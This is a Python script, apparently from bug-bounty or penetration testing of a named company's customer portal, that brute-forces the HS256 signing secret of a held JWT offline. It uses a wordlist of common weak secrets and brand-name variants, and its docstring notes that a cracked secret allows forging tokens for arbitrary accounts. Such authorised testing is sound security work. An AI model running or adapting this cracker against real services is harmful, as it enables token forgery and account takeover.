#!/usr/bin/env python3
"""SAQR session4: OFFLINE HS256 secret strength check on our OWN portal token.

No target requests involved - pure local crypto against a token we already
hold. Bounded dictionary (common weak secrets + brand/app words). If the
secret cracks, tokens can be forged for arbitrary account_id (ATO class).
"""
import base64
import hashlib
import hmac
import json
import time
from pathlib import Path

TOK = json.load(open("/home/z/my-project/secrets/tokens/ct-portal-token.json"))["token"]
OUT = Path("/home/z/my-project/saqr-ai/runs/corporatetools/battery13-hs256-offline.json")


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def verify(token, secret):
    h, p, s = token.split(".")
    mac = hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
    return hmac.compare_digest(b64u(mac), s)


candidates = []
# generic weak
candidates += ["secret", "changeme", "change-me", "password", "password1",
               "test", "testing", "dev", "development", "staging", "prod",
               "production", "jwt", "jwtsecret", "jwt_secret", "token_secret",
               "supersecret", "super-secret", "topsecret", "letmein",
               "admin", "admin123", "qwerty", "123456", "1234567890",
               "abc123", "iloveyou", "dragon", "monkey", "sunshine",
               "princess", "welcome", "welcome1", "P@ssw0rd", "P@ssword1"]
# brand/app words
brands = ["corporatetools", "corporate-tools", "corporatetools.com",
          "corporate tools", "onlineaccount", "onlineaccount.net",
          "northwestregisteredagent", "northwest", "nwra",
          "northwestregisteredagent.com", "ct", "ctools", "corptools",
          "tolvix", "ctapi", "ctapi3", "ctfrontend", "bronk", "bronk-builder",
          "keycloak", "onlinect", "myct", "ct portal", "portal"]
for b in brands:
    candidates += [b, b.upper(), b.capitalize(), b + "123", b + "2024",
                   b + "2025", b + "2026", b + "!", b + "_secret", b + "-secret",
                   b + "secret", b + "Secret", b + "1!"]
# jwt-related boilerplate
candidates += ["your-256-bit-secret", "your_jwt_secret", "your-256-bit-secret-key",
               "s3cr3t", "s3cret", "secr3t", "sk_test", "sk_live", "api_secret",
               "shared_secret", "app_secret", "client_secret", "hs256-secret",
               "secretkey", "secret_key", "secret-key", "signing_key",
               "signing-secret", "signing_secret", "token", "tokens"]

candidates = list(dict.fromkeys(candidates))
t0 = time.time()
found = None
for c in candidates:
    if verify(TOK, c):
        found = c
        break
res = {
    "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    "handle": "xxssrf",
    "note": "offline dictionary against own token; no target traffic",
    "candidates_tried": len(candidates),
    "duration_s": round(time.time() - t0, 2),
    "cracked": bool(found),
    "secret_found": found,
}
OUT.write_text(json.dumps(res, indent=1))
print(json.dumps(res, indent=1))
